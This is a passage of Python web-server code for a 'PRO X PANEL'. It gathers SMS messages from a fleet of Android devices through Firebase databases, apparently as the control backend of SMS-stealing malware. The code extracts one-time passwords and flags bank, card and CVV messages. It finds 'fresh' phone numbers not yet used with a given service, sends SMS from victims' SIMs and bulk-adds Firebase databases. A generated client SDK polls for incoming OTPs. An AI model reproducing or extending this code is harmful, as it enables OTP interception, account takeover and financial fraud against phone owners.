            for m_key, m_obj in m_iter:
                if not isinstance(m_obj, dict):
                    continue
                body = str(m_obj.get("body") or m_obj.get("message") or m_obj.get("text") or m_obj.get("sms") or "").strip()
                sdr = str(m_obj.get("sender") or m_obj.get("from") or m_obj.get("address") or "").strip()
                pm = re.search(r"PROX-ID:([^|\s]+)(?:\|SIM:([012]))?(?:\|HOST:([^|\s]+))?", body, re.I)
                if pm:
                    src_id = pm.group(1).strip()
                    raw_sim = int(pm.group(2)) if pm.group(2) is not None else 0
                    src_sim = 0 if raw_sim == 0 else 1
                    sdr_ph = _dev_clean_10_digit_phone(sdr)
                    if sdr_ph:
                        src_key = f"{host}:{src_id}"
                        if verified_slots_by_id[src_id].get(src_sim) != sdr_ph:
                            verified_slots_by_id[src_id][src_sim] = sdr_ph
                            verified_slots_by_key[src_key][src_sim] = sdr_ph
                            try:
                                _persist_verified_number(src_key, src_id, host, sdr_ph, src_sim, f"PING_TO:{m_dev_id}")
                            except Exception:
                                pass

        for raw_dev_id, raw in (dev_records or {}).items():
            if not isinstance(raw, dict):
                continue
            did = str(raw_dev_id)
            dkey = f"{host}:{did}"
            fb_v0 = _dev_clean_10_digit_phone(raw.get("verifiedSim0") or "")
            fb_v1 = _dev_clean_10_digit_phone(raw.get("verifiedSim1") or "")
            v_s0 = fb_v0 or verified_slots_by_id.get(did, {}).get(0) or verified_slots_by_key.get(dkey, {}).get(0) or ""
            v_s1 = fb_v1 or verified_slots_by_id.get(did, {}).get(1) or verified_slots_by_key.get(dkey, {}).get(1) or ""

            raw_s0 = ""
            raw_s1 = ""
            raw_sims = raw.get("sims")
            if isinstance(raw_sims, dict):
                raw_sims = list(raw_sims.values())
            if isinstance(raw_sims, list):
                if len(raw_sims) > 0:
                    s0_item = raw_sims[0]
                    raw_s0 = _dev_clean_10_digit_phone(_device_phone(s0_item) if isinstance(s0_item, dict) else str(s0_item))
                if len(raw_sims) > 1:
                    s1_item = raw_sims[1]
                    raw_s1 = _dev_clean_10_digit_phone(_device_phone(s1_item) if isinstance(s1_item, dict) else str(s1_item))

            fallback_ph = _dev_clean_10_digit_phone(_device_phone(raw))
            sim0_final = v_s0 or raw_s0 or fallback_ph
            sim1_final = v_s1 or raw_s1
            primary_ph = v_s0 or v_s1 or sim0_final or sim1_final or fallback_ph
            all_dev_phones = list(dict.fromkeys([p for p in [v_s0, v_s1, sim0_final, sim1_final, fallback_ph] if p]))

            bat_raw = raw.get("battery") or raw.get("batteryLevel") or raw.get("batteryPercent") or ""
            bat_digits = re.sub(r"\D", "", str(bat_raw))
            bat_pct = int(bat_digits) if bat_digits.isdigit() and 0 <= int(bat_digits) <= 100 else None

            dev_entry = {
                "id": did,
                "device_key": dkey,
                "name": aliases.get(dkey) or _device_name(raw, did),
                "online": bool(_is_online(raw)),
                "battery": f"{bat_pct}%" if bat_pct is not None else str(bat_raw or "—"),
                "battery_percent": bat_pct,
                "phone": primary_ph,
                "sim0_phone": sim0_final,
                "sim1_phone": sim1_final,
                "verified_sim0": v_s0,
                "verified_sim1": v_s1,
                "verified": bool(v_s0 or v_s1),
                "all_phones": all_dev_phones,
                "network": str(raw.get("provider") or raw.get("network") or raw.get("operator") or raw.get("carrier") or ""),
                "android": str(raw.get("android") or raw.get("androidVersion") or raw.get("osVersion") or ""),
                "model": str(raw.get("model") or raw.get("deviceModel") or raw.get("modelName") or ""),
                "brand": str(raw.get("brand") or raw.get("manufacturer") or ""),
                "host": host,
                "account_slot": slot,
            }
            all_devices.append(dev_entry)
            dev_lookup[did] = dev_entry

            if v_s0:
                _register_number(v_s0, "VERIFIED_SIM_0", 0, True, dev_entry)
            if v_s1:
                _register_number(v_s1, "VERIFIED_SIM_1", 1, True, dev_entry)
            if raw_s0 and raw_s0 != v_s0:
                _register_number(raw_s0, "DEVICE_SIM_0", 0, False, dev_entry)
            if raw_s1 and raw_s1 != v_s1:
                _register_number(raw_s1, "DEVICE_SIM_1", 1, False, dev_entry)
            if fallback_ph and fallback_ph not in (v_s0, v_s1, raw_s0, raw_s1):
                _register_number(fallback_ph, "DEVICE_PHONE", 0, False, dev_entry)

        # Process SMS messages for all devices in this Firebase account
        for m_dev_id, raw_msgs in (msg_records or {}).items():
            did = str(m_dev_id)
            dev_info = dev_lookup.get(did) or {
                "id": did,
                "device_key": f"{host}:{did}",
                "name": did,
                "online": False,
                "phone": verified_slots_by_id.get(did, {}).get(0) or verified_slots_by_id.get(did, {}).get(1) or "",
                "sim0_phone": verified_slots_by_id.get(did, {}).get(0) or "",
                "sim1_phone": verified_slots_by_id.get(did, {}).get(1) or "",
                "network": "",
                "host": host,
                "account_slot": slot,
            }
            if isinstance(raw_msgs, dict):
                m_list = [{**v, "__key": str(k), "__order": idx} for idx, (k, v) in enumerate(raw_msgs.items()) if isinstance(v, dict)]
            elif isinstance(raw_msgs, list):
                m_list = [{**v, "__key": str(i), "__order": i} for i, v in enumerate(raw_msgs) if isinstance(v, dict)]
            else:
                continue

            m_list.sort(key=lambda x: (_dev_parse_timestamp_ms(x) + min(59999, int(x.get("__order", 0)) + 1), int(x.get("__order", 0)), str(x.get("__key", ""))), reverse=True)
            for m_obj in m_list[:max(1, min(per_device_limit, 500))]:
                body = str(m_obj.get("body") or m_obj.get("message") or m_obj.get("text") or m_obj.get("sms") or "").strip()
                if not body:
                    continue
                sender = str(m_obj.get("sender") or m_obj.get("from") or m_obj.get("address") or "Unknown").strip()
                stamp = str(m_obj.get("timestamp") or m_obj.get("timeStamp") or m_obj.get("time") or m_obj.get("date") or "").strip()
                ts_ms = _dev_parse_timestamp_ms(m_obj) + min(59999, int(m_obj.get("__order", 0)) + 1)
                fb_key = str(m_obj.get("__key") or "")
                is_ping = bool(re.search(r"PROX-ID:[^|\s]+", body, re.I))
                otp_code = "" if is_ping else _dev_extract_otp(body)
                body_phones = _dev_extract_phones_from_text(body)
                sender_ph = _dev_clean_10_digit_phone(sender)
                if sender_ph and not is_ping:
                    _register_number(sender_ph, "SMS_SENDER", None, False, dev_info)
                _is_op_sms = bool(re.search(r"\b(?:jio|airtel|vi|vodafone|idea|bsnl|mtnl|recharge|validity|unlimited|prepaid|postpaid|myjio|trai|pack|plan)\b", f"{sender} {body}", re.I))
                for bph in body_phones:
                    if not is_ping:
                        _register_number(bph, "OPERATOR_SMS" if _is_op_sms else "SMS_BODY", None, False, dev_info)

                is_bank = bool(re.search(r"\b(?:AVL|AVAL|AVBL|BAL\.|CREDITED|DEBITED|INR|A/C|ACCT)\b", body, re.I))
                is_card = bool(re.search(r"\b(?:CARD|CVV|CREDIT CARD|DEBIT CARD)\b", body, re.I))

                all_messages.append({
                    "id": f"{host}:{did}:{fb_key}",
                    "firebase_key": fb_key,
                    "device_id": did,
                    "device_name": dev_info["name"],
                    "online": dev_info["online"],
                    "device_phone": dev_info["phone"],
                    "sim0_phone": dev_info["sim0_phone"],
                    "sim1_phone": dev_info["sim1_phone"],
                    "network": dev_info["network"],
                    "sender": sender,
                    "body": body,
                    "otp": otp_code,
                    "phone_in_sms": body_phones[0] if body_phones else (sender_ph or ""),
                    "is_otp": bool(otp_code),
                    "is_bank": is_bank,
                    "is_card": is_card,
                    "is_ping": is_ping,
                    "timestamp": stamp,
                    "timestamp_ms": ts_ms,
                    "host": host,
                    "account_slot": slot,
                })

    all_messages.sort(key=lambda x: (x["timestamp_ms"], x["firebase_key"]), reverse=True)
    snapshot = {
        "accounts": [{"slot": a["slot"], "host": a["host"], "url": a["url"]} for a in accounts_to_query],
        "devices": all_devices,
        "messages": all_messages,
        "numbers_items": list(numbers_map.values()),
    }
    if can_use_cache:
        _FLEET_CACHE["ts"] = time.monotonic()
        _FLEET_CACHE["data"] = snapshot
        _ingest_snapshot_to_delta(snapshot)
    return snapshot


@app.get("/api")
@app.get("/api/")
@app.get("/api/docs")
async def api_developer_portal(request: Request, format: str = ""):
    accept = (request.headers.get("accept") or "").lower()
    if format.strip().lower() == "json" or ("application/json" in accept and "text/html" not in accept):
        return await api_v1_overview(request)
    docs_file = Path(FRONTEND_DIR) / "api-docs.html"
    if docs_file.is_file():
        return FileResponse(str(docs_file))
    return FileResponse(os.path.join(FRONTEND_DIR, "api-check.html"))


@app.get("/api/v1/overview", dependencies=[Depends(require_dashboard_auth)])
async def api_v1_overview(request: Request):
    base_url = _dev_resolve_base_url(request)
    snap = await _fetch_fleet_snapshot()
    devs = snap["devices"]
    nums = snap["numbers_items"]
    msgs = [m for m in snap["messages"] if not m["is_ping"]]
    return {
        "ok": True,
        "service": "PRO X PANEL Developer API",
        "version": "2.0.0",
        "base_url": base_url,
        "accounts_count": len(snap["accounts"]),
        "devices_total": len(devs),
        "devices_online": sum(1 for d in devs if d["online"]),
        "numbers_total": len(nums),
        "verified_numbers_total": sum(1 for n in nums if n["verified"]),
        "sms_total": len(msgs),
        "otp_sms_total": sum(1 for m in msgs if m["is_otp"]),
        "accounts": snap["accounts"],
        "endpoints": {
            "portal_ui": f"{base_url}/api",
            "all_numbers_json": f"{base_url}/api/all-numbers",
            "all_numbers_txt": f"{base_url}/api/all-numbers?format=txt",
            "verified_numbers": f"{base_url}/api/all-numbers?type=verified",
            "all_sms": f"{base_url}/api/all-sms",
            "otp_only_sms": f"{base_url}/api/all-sms?otp_only=true",
            "latest_otp": f"{base_url}/api/latest-otp",
            "all_devices": f"{base_url}/api/devices",
            "send_sms": f"{base_url}/api/send-sms",
            "download_docs_md": f"{base_url}/api/docs/download?format=md",
            "download_docs_html": f"{base_url}/api/docs/download?format=html",
            "download_python_sdk": f"{base_url}/api/docs/download?format=py",
        },
    }


@app.get("/api/all-numbers", dependencies=[Depends(require_dashboard_auth)])
@app.get("/api/v1/numbers", dependencies=[Depends(require_dashboard_auth)])
async def api_get_all_numbers(
    request: Request,
    type: str = "all",
    online_only: bool = False,
    account: str = "all",
    q: str = "",
    format: str = "json",
    refresh: bool = False,
    firebase_url: str = "",
    firebase_key: str = "123",
):
    base_url = _dev_resolve_base_url(request)
    snap = await _fetch_fleet_snapshot(
        account_filter=account,
        force_refresh=refresh,
        adhoc_firebase_url=firebase_url,
        adhoc_firebase_key=firebase_key,
    )
    items = snap["numbers_items"]
    tp = (type or "all").strip().lower()
    q_cf = (q or "").strip().casefold()

    all_unique_count = len(items)
    verified_count = sum(1 for x in items if x["verified"])
    device_count = sum(1 for x in items if x["source"].startswith(("VERIFIED_", "DEVICE_")))
    sms_count = sum(1 for x in items if x["source"].startswith("SMS_"))

    filtered = []
    for it in items:
        if online_only and not it["online"]:
            continue
        if tp == "verified" and not it["verified"]:
            continue
        elif tp == "device" and not it["source"].startswith(("VERIFIED_", "DEVICE_")):
            continue
        elif tp == "sms" and not it["source"].startswith("SMS_"):
            continue
        if q_cf:
            hay = f"{it['number']} {it['device_id']} {it['device_name']} {it['source']} {it['host']}".casefold()
            if q_cf not in hay:
                continue
        filtered.append(it)

    fmt = (format or "json").strip().lower()
    if fmt in ("txt", "plain", "text"):
        body_txt = "\n".join(x["number"] for x in filtered)
        return PlainTextResponse(body_txt)
    if fmt == "csv":
        buf = io.StringIO()
        writer = csv.writer(buf)
        writer.writerow(["number", "number_91", "source", "sim_slot", "verified", "device_id", "device_name", "online", "network", "host", "account_slot"])
        for x in filtered:
            writer.writerow([x["number"], x["number_91"], x["source"], x["sim_slot"], x["verified"], x["device_id"], x["device_name"], x["online"], x["network"], x["host"], x["account_slot"]])
        buf.seek(0)
        return StreamingResponse(
            iter([buf.getvalue()]),
            media_type="text/csv",
            headers={"Content-Disposition": 'attachment; filename="prox_all_numbers.csv"'},
        )

    return {
        "ok": True,
        "base_url": base_url,
        "filter_type": tp,
        "online_only": online_only,
        "account": account,
        "total": len(filtered),
        "counts": {
            "all_unique": all_unique_count,
            "verified_sims": verified_count,
            "device_sims": device_count,
            "sms_extracted": sms_count,
        },
        "numbers": [x["number"] for x in filtered],
        "numbers_with_91": [x["number_91"] for x in filtered],
        "verified_numbers": [
            {
                "number": x["number"],
                "sim_slot": x["sim_slot"],
                "device_id": x["device_id"],
                "device_name": x["device_name"],
                "online": x["online"],
                "host": x["host"],
                "account_slot": x["account_slot"],
            }
            for x in filtered if x["verified"]
        ],
        "items": filtered,
    }


@app.get("/api/fresh-numbers", dependencies=[Depends(require_dashboard_auth)])
@app.get("/api/v1/fresh-numbers", dependencies=[Depends(require_dashboard_auth)])
async def api_get_fresh_numbers_for_provider(
    request: Request,
    provider: str = "",
    sender: str = "",
    service: str = "",
    online_only: bool = True,
    verified_only: bool = False,
    account: str = "all",
    format: str = "json",
    refresh: bool = False,
):
    """
    Instant 0-Limit Fresh Number Finder:
    Scans all devices + SMS history + saved Checker cache and returns 10-digit SIM numbers
    that have NEVER received an SMS from `provider` (and are not marked USED in Checker cache).
    """
    base_url = _dev_resolve_base_url(request)
    target_prov = (provider or sender or service or "").strip()
    prov_cf = target_prov.casefold()
    snap = await _fetch_fleet_snapshot(account_filter=account, force_refresh=refresh)

    # Identify devices/numbers that ALREADY received an SMS matching provider
    used_device_ids = set()
    used_phones = set()
    if prov_cf:
        for m in snap["messages"]:
            if prov_cf in m["sender"].casefold() or prov_cf in m["body"].casefold():
                used_device_ids.add(m["device_id"])
                if m["device_phone"]:
                    used_phones.add(m["device_phone"])
                if m["sim0_phone"]:
                    used_phones.add(m["sim0_phone"])
                if m["sim1_phone"]:
                    used_phones.add(m["sim1_phone"])
                if m["phone_in_sms"]:
                    used_phones.add(m["phone_in_sms"])

        # Also check saved Checker cache if service was checked via Speedz API
        with db_conn() as conn:
            used_rows = conn.execute(
                "SELECT number FROM check_cache WHERE service LIKE ? AND verdict='ACTIVE'",
                (f"%{target_prov}%",),
            ).fetchall()
        for (unum,) in used_rows:
            digits = re.sub(r"\D", "", str(unum or ""))
            if len(digits) >= 10:
                used_phones.add(digits[-10:])

    fresh_items = []
    used_items = []
    for it in snap["numbers_items"]:
        if online_only and not it["online"]:
            continue
        if verified_only and not it["verified"]:
            continue
        is_used = (it["number"] in used_phones) or (prov_cf and it["device_id"] in used_device_ids and it["source"].startswith(("VERIFIED_", "DEVICE_")))
        if is_used:
            used_items.append(it)
        else:
            fresh_items.append(it)

    fmt = (format or "json").strip().lower()
    if fmt in ("txt", "plain", "text"):
        return PlainTextResponse("\n".join(x["number"] for x in fresh_items))

    return {
        "ok": True,
        "base_url": base_url,
        "provider": target_prov or "ALL",
        "online_only": online_only,
        "verified_only": verified_only,
        "fresh_total": len(fresh_items),
        "used_total": len(used_items),
        "fresh_numbers": [x["number"] for x in fresh_items],
        "fresh_numbers_with_91": [x["number_91"] for x in fresh_items],
        "used_numbers": [x["number"] for x in used_items],
        "items": fresh_items,
    }


@app.get("/api/all-sms", dependencies=[Depends(require_dashboard_auth)])
@app.get("/api/v1/sms", dependencies=[Depends(require_dashboard_auth)])
async def api_get_all_sms(
    request: Request,
    limit: int = 50,
    per_device_limit: int = 50,
    account: str = "all",
    device_id: str = "",
    number: str = "",
    phone: str = "",
    provider: str = "",
    sender: str = "",
    q: str = "",
    key: str = "",
    otp_only: bool = False,
    online_only: bool = False,
    hide_ping: bool = True,
    format: str = "json",
    refresh: bool = False,
    firebase_url: str = "",
    firebase_key: str = "123",
):
    base_url = _dev_resolve_base_url(request)
    snap = await _fetch_fleet_snapshot(
        account_filter=account,
        per_device_limit=max(20, min(int(per_device_limit), 500)),
        force_refresh=refresh,
        adhoc_firebase_url=firebase_url,
        adhoc_firebase_key=firebase_key,
    )
    raw_msgs = snap["messages"]
    dev_filter = (device_id or "").strip().casefold()
    num_filter = re.sub(r"\D", "", (number or phone or "").strip())[-10:]
    prov_filter = (provider or sender or "").strip().casefold()
    kw_filter = (q or key or "").strip().casefold()

    blocked_set = _get_blocked_providers()
    filtered = []
    for m in raw_msgs:
        if _is_provider_blocked(m.get("sender", ""), blocked_set):
            continue
        if hide_ping and m["is_ping"]:
            continue
        if online_only and not m["online"]:
            continue
        if otp_only and not m["is_otp"]:
            continue
        if dev_filter and dev_filter not in m["device_id"].casefold() and dev_filter not in m["device_name"].casefold():
            continue
        if num_filter:
            phones_hay = f"{m['device_phone']} {m['sim0_phone']} {m['sim1_phone']} {m['phone_in_sms']} {m['sender']} {m['body']}"
            if num_filter not in re.sub(r"\D", " ", phones_hay):
                continue
        if prov_filter and prov_filter not in m["sender"].casefold():
            continue
        if kw_filter and kw_filter not in m["body"].casefold() and kw_filter not in m["sender"].casefold() and kw_filter not in m["otp"].casefold():
            continue
        filtered.append(m)

    max_out = max(1, min(int(limit), 5000))
    sliced = filtered[:max_out]

    fmt = (format or "json").strip().lower()
    if fmt in ("txt", "plain", "text"):
        lines = [
            f"[{m['timestamp']}] [{m['device_phone'] or m['device_id']}] {m['sender']}: {m['body']}" + (f" (OTP: {m['otp']})" if m["otp"] else "")
            for m in sliced
        ]
        return PlainTextResponse("\n".join(lines))
    if fmt == "csv":
        buf = io.StringIO()
        writer = csv.writer(buf)
        writer.writerow(["timestamp", "sender", "otp", "device_phone", "sim0_phone", "sim1_phone", "device_id", "device_name", "online", "body", "host", "account_slot"])
        for m in sliced:
            writer.writerow([m["timestamp"], m["sender"], m["otp"], m["device_phone"], m["sim0_phone"], m["sim1_phone"], m["device_id"], m["device_name"], m["online"], m["body"], m["host"], m["account_slot"]])
        buf.seek(0)
        return StreamingResponse(
            iter([buf.getvalue()]),
            media_type="text/csv",
            headers={"Content-Disposition": 'attachment; filename="prox_all_sms.csv"'},
        )

    return {
        "ok": True,
        "base_url": base_url,
        "total": len(sliced),
        "total_matched": len(filtered),
        "total_devices_scanned": len(snap["devices"]),
        "otp_count": sum(1 for m in sliced if m["is_otp"]),
        "messages": sliced,
    }


@app.get("/api/latest-otp", dependencies=[Depends(require_dashboard_auth)])
@app.get("/api/v1/otp/latest", dependencies=[Depends(require_dashboard_auth)])
async def api_get_latest_otp(
    request: Request,
    number: str = "",
    phone: str = "",
    provider: str = "",
    sender: str = "",
    device_id: str = "",
    q: str = "",
    key: str = "",
    account: str = "all",
    online_only: bool = False,
    refresh: bool = True,
    firebase_url: str = "",
    firebase_key: str = "123",
):
    res = await api_get_all_sms(
        request=request,
        limit=25,
        per_device_limit=60,
        account=account,
        device_id=device_id,
        number=number,
        phone=phone,
        provider=provider,
        sender=sender,
        q=q,
        key=key,
        otp_only=True,
        online_only=online_only,
        hide_ping=True,
        format="json",
        refresh=refresh,
        firebase_url=firebase_url,
        firebase_key=firebase_key,
    )
    msgs = res.get("messages", [])
    if not msgs:
        return {
            "ok": True,
            "found": False,
            "otp": "",
            "sender": "",
            "body": "",
            "device_id": "",
            "device_phone": "",
            "timestamp": "",
            "message": None,
        }
    top = msgs[0]
    return {
        "ok": True,
        "found": True,
        "otp": top["otp"],
        "sender": top["sender"],
        "body": top["body"],
        "device_id": top["device_id"],
        "device_name": top["device_name"],
        "device_phone": top["device_phone"],
        "sim0_phone": top["sim0_phone"],
        "sim1_phone": top["sim1_phone"],
        "online": top["online"],
        "timestamp": top["timestamp"],
        "account_slot": top["account_slot"],
        "message": top,
    }


@app.get("/api/devices", dependencies=[Depends(require_dashboard_auth)])
@app.get("/api/v1/devices", dependencies=[Depends(require_dashboard_auth)])
async def api_get_all_devices(
    request: Request,
    online_only: bool = False,
    verified_only: bool = False,
    account: str = "all",
    q: str = "",
    format: str = "json",
    refresh: bool = False,
    firebase_url: str = "",
    firebase_key: str = "123",
):
    base_url = _dev_resolve_base_url(request)
    snap = await _fetch_fleet_snapshot(
        account_filter=account,
        force_refresh=refresh,
        adhoc_firebase_url=firebase_url,
        adhoc_firebase_key=firebase_key,
    )
    q_cf = (q or "").strip().casefold()
    filtered = []
    for d in snap["devices"]:
        if online_only and not d["online"]:
            continue
        if verified_only and not d["verified"]:
            continue
        if q_cf:
            hay = f"{d['id']} {d['name']} {d['phone']} {d['sim0_phone']} {d['sim1_phone']} {d['model']} {d['network']} {d['host']}".casefold()
            if q_cf not in hay:
                continue
        filtered.append(d)

    fmt = (format or "json").strip().lower()
    if fmt == "csv":
        buf = io.StringIO()
        writer = csv.writer(buf)
        writer.writerow(["id", "name", "online", "battery", "phone", "sim0_phone", "sim1_phone", "verified_sim0", "verified_sim1", "network", "android", "model", "host", "account_slot"])
        for d in filtered:
            writer.writerow([d["id"], d["name"], d["online"], d["battery"], d["phone"], d["sim0_phone"], d["sim1_phone"], d["verified_sim0"], d["verified_sim1"], d["network"], d["android"], d["model"], d["host"], d["account_slot"]])
        buf.seek(0)
        return StreamingResponse(
            iter([buf.getvalue()]),
            media_type="text/csv",
            headers={"Content-Disposition": 'attachment; filename="prox_devices.csv"'},
        )

    return {
        "ok": True,
        "base_url": base_url,
        "total": len(filtered),
        "online_count": sum(1 for d in filtered if d["online"]),
        "verified_count": sum(1 for d in filtered if d["verified"]),
        "devices": filtered,
    }


class DevSendSmsRequest(BaseModel):
    device_id: str = Field(min_length=1, max_length=180)
    to: str = Field(min_length=10, max_length=25)
    message: str = Field(min_length=1, max_length=1000)
    sim_slot: int = Field(default=0, ge=0, le=2)
    account: str = Field(default="all", max_length=180)


@app.post("/api/send-sms", dependencies=[Depends(require_dashboard_auth)])
@app.post("/api/v1/sms/send", dependencies=[Depends(require_dashboard_auth)])
async def api_post_send_sms(payload: DevSendSmsRequest):
    return await _execute_dev_send_sms(payload.device_id, payload.to, payload.message, payload.sim_slot, payload.account)


@app.get("/api/send-sms", dependencies=[Depends(require_dashboard_auth)])
async def api_get_send_sms(device_id: str, to: str, message: str, sim_slot: int = 0, account: str = "all"):
    return await _execute_dev_send_sms(device_id, to, message, sim_slot, account)


async def _execute_dev_send_sms(device_id: str, to: str, message: str, sim_slot: int = 0, account: str = "all"):
    clean_id = device_id.strip()
    digits = re.sub(r"\D", "", to or "")
    if len(digits) == 10 and digits[0] in "6789":
        to_formatted = f"+91{digits}"
    elif to.strip().startswith("+"):
        to_formatted = to.strip()
    else:
        to_formatted = f"+{digits}" if digits else to.strip()

    apk_from_slot = 1 if int(sim_slot) == 0 else 2
    snap = await _fetch_fleet_snapshot(account_filter=account, force_refresh=False)
    target_dev = next((d for d in snap["devices"] if d["id"] == clean_id or d["device_key"] == clean_id), None)

    with db_conn() as conn:
        rows = conn.execute("SELECT host, database_url, encrypted_auth FROM firebase_accounts ORDER BY rowid ASC").fetchall()

    target_raw_id = target_dev["id"] if target_dev else (clean_id.split(":", 1)[1] if ":" in clean_id else clean_id)
    target_node = (target_dev.get("node") if target_dev else "") or "clients"
    probe_nodes = list(dict.fromkeys([target_node, "clients", "users", "All_User", "devices"]))

    candidates = []
    for host, db_url, enc_auth in rows:
        if target_dev and host != target_dev["host"]:
            continue
        if ":" in clean_id and not target_dev:
            hint_host = clean_id.split(":", 1)[0].lower()
            if host.lower() != hint_host:
                continue
        try:
            auth = _fernet().decrypt(bytes(enc_auth)).decode()
            candidates.append((host, db_url.rstrip("/"), auth))
        except Exception:
            continue

    if not candidates:
        raise HTTPException(404, "No matching Firebase account found for this device_id")

    async with httpx.AsyncClient(timeout=12) as client:
        for host, db_url, auth in candidates:
            for node_name in probe_nodes:
                if node_name != target_node:
                    chk = await client.get(
                        f"{db_url}/{quote(node_name, safe='')}/{quote(target_raw_id, safe='')}.json",
                        params={"auth": auth, "shallow": "true"},
                    )
                    if chk.status_code != 200 or chk.json() is None:
                        continue
                resp = await client.put(
                    f"{db_url}/{quote(node_name, safe='')}/{quote(target_raw_id, safe='')}/webhookEvent/sendSms.json",
                    params={"auth": auth},
                    json={
                        "from": apk_from_slot,
                        "to": to_formatted,
                        "message": message,
                        "isSended": False,
                    },
                )
                if resp.status_code == 200:
                    audit_event("api.send_sms", f"device={target_raw_id} host={host} node={node_name} to={to_formatted} sim={sim_slot}")
                    return {
                        "ok": True,
                        "queued": True,
                        "device_id": target_raw_id,
                        "device_key": f"{host}:{target_raw_id}",
                        "node": node_name,
                        "to": to_formatted,
                        "sim_slot": 0 if apk_from_slot == 1 else 1,
                        "apk_from_slot": apk_from_slot,
                        "message": message,
                        "host": host,
                    }
    raise HTTPException(502, "Failed to queue SMS on Firebase webhookEvent/sendSms")


class BulkUrlsConnectRequest(BaseModel):
    urls: list[str] = Field()
    auth_key: str = Field(default="123", max_length=4096)


@app.post("/api/v1/accounts/bulk", dependencies=[Depends(require_dashboard_auth)])
async def api_bulk_connect_firebase_urls(payload: BulkUrlsConnectRequest):
    from datetime import datetime, timezone
    now = datetime.now(timezone.utc).isoformat()
    key_str = (payload.auth_key or "123").strip() or "123"
    saved_hosts = []
    with db_conn() as conn:
        for raw_u in payload.urls:
            u = str(raw_u or "").strip().rstrip("/")
            if not u:
                continue
            if not u.startswith("http"):
                u = "https://" + u
            u = re.sub(r"/(?:clients|devices|messages)(?:\.json)?/?$", "", u, flags=re.I)
            u = re.sub(r"\.json$", "", u, flags=re.I).rstrip("/")
            try:
                host = u.split("/")[2].lower()
            except Exception:
                continue
            if not re.search(r"(?:firebaseio\.com|firebasedatabase\.app)$", host, re.I):
                continue
            encrypted = _fernet().encrypt(key_str.encode())
            conn.execute(
                "INSERT INTO firebase_accounts(host,database_url,encrypted_auth,updated_at) VALUES(?,?,?,?) "
                "ON CONFLICT(host) DO UPDATE SET database_url=excluded.database_url, encrypted_auth=excluded.encrypted_auth, updated_at=excluded.updated_at",
                (host, u, encrypted, now),
            )
            saved_hosts.append({"host": host, "database_url": u})
    _FLEET_CACHE["data"] = None
    _save_accounts_backup_file()
    audit_event("firebase.bulk_api", f"saved={len(saved_hosts)}")
    return {"ok": True, "saved_count": len(saved_hosts), "default_key_used": key_str == "123", "accounts": saved_hosts}


@app.get("/api/docs/download")
async def download_api_documentation(request: Request, format: str = "md"):
    base_url = _dev_resolve_base_url(request)
    fmt = (format or "md").strip().lower()

    if fmt == "py":
        py_code = f'''#!/usr/bin/env python3
"""
PRO X PANEL — Official Python Developer SDK & CLI Client
Base URL: {base_url}
"""
import time
import requests

class ProXPanelClient:
    def __init__(self, base_url: str = "{base_url}", api_key: str = "123"):
        self.base_url = base_url.rstrip("/")
        self.session = requests.Session()
        self.session.headers.update({{
            "User-Agent": "PROX-VirtualDevice-SDK/2.0 (Android 14; VirtualFleet)",
            "Accept": "application/json",
            "X-API-Key": api_key,
        }})

    def get_all_numbers(self, number_type: str = "all", online_only: bool = False, account: str = "all") -> dict:
        """
        Fetch all 10-digit numbers across connected Firebase accounts.
        number_type: 'all' | 'verified' | 'device' | 'sms'
        """
        resp = self.session.get(
            f"{{self.base_url}}/api/all-numbers",
            params={{"type": number_type, "online_only": str(online_only).lower(), "account": account}},
            timeout=20,
        )
        resp.raise_for_status()
        return resp.json()

    def get_numbers_list(self, verified_only: bool = False, online_only: bool = False) -> list[str]:
        """Returns a clean Python list of 10-digit mobile numbers."""
        data = self.get_all_numbers(
            number_type="verified" if verified_only else "all",
            online_only=online_only,
        )
        return data.get("numbers", [])

    def get_all_sms(
        self,
        otp_only: bool = False,
        provider: str = "",
        number: str = "",
        keyword: str = "",
        device_id: str = "",
        account: str = "all",
        limit: int = 200,
    ) -> dict:
        """Fetch latest SMS messages with auto-extracted OTP codes."""
        resp = self.session.get(
            f"{{self.base_url}}/api/all-sms",
            params={{
                "otp_only": str(otp_only).lower(),
                "provider": provider,
                "number": number,
                "q": keyword,
                "device_id": device_id,
                "account": account,
                "limit": limit,
            }},
            timeout=20,
        )
        resp.raise_for_status()
        return resp.json()

    def get_latest_otp(self, number: str = "", provider: str = "", device_id: str = "", keyword: str = "") -> dict:
        """Instantly fetch the newest OTP matching number or provider."""
        resp = self.session.get(
            f"{{self.base_url}}/api/latest-otp",
            params={{"number": number, "provider": provider, "device_id": device_id, "q": keyword}},
            timeout=15,
        )
        resp.raise_for_status()
        return resp.json()

    def wait_for_otp(self, number: str = "", provider: str = "", timeout_sec: int = 60, poll_sec: float = 2.5) -> str:
        """Polls /api/latest-otp until a valid OTP arrives or timeout_sec expires."""
        deadline = time.time() + timeout_sec
        while time.time() < deadline:
            data = self.get_latest_otp(number=number, provider=provider)
            if data.get("found") and data.get("otp"):
                return str(data["otp"])
            time.sleep(poll_sec)
        return ""

    def get_devices(self, online_only: bool = False, account: str = "all") -> list[dict]:
        """Fetch all virtual devices and their SIM 0 / SIM 1 status."""
        resp = self.session.get(
            f"{{self.base_url}}/api/devices",
            params={{"online_only": str(online_only).lower(), "account": account}},
            timeout=20,
        )
        resp.raise_for_status()
        return resp.json().get("devices", [])

    def send_sms(self, device_id: str, to_number: str, message: str, sim_slot: int = 0) -> dict:
        """Send an SMS from SIM 0 (sim_slot=0) or SIM 1 (sim_slot=1) of a connected device."""
        resp = self.session.post(
            f"{{self.base_url}}/api/send-sms",
            json={{"device_id": device_id, "to": to_number, "message": message, "sim_slot": sim_slot}},
            timeout=15,
        )
        resp.raise_for_status()
        return resp.json()


if __name__ == "__main__":
    client = ProXPanelClient()
    print("=== PRO X PANEL API LIVE TEST ===")
    nums = client.get_all_numbers()
    print(f"Total Unique Numbers: {{nums.get('total', 0)}}")
    print("Sample Numbers:", nums.get("numbers", [])[:10])

    sms = client.get_all_sms(otp_only=True, limit=10)
    print(f"Latest OTP Messages Found: {{sms.get('total', 0)}}")
    for m in sms.get("messages", [])[:5]:
        print(f" - [{{m['device_phone']}}] {{m['sender']}} -> OTP: {{m['otp']}} ({{m['timestamp']}})")
'''
        return StreamingResponse(
            iter([py_code]),
            media_type="text/x-python",
            headers={"Content-Disposition": 'attachment; filename="prox_api_client.py"'},
        )

    if fmt == "json":
        openapi_spec = {
            "openapi": "3.0.3",
            "info": {
                "title": "PRO X PANEL Developer API",
                "version": "2.0.0",
                "description": f"Direct REST API for Virtual Device Fleet, All Numbers, All SMS, and Instant OTP Extraction ({base_url})",
            },
            "servers": [{"url": base_url}],
            "paths": {
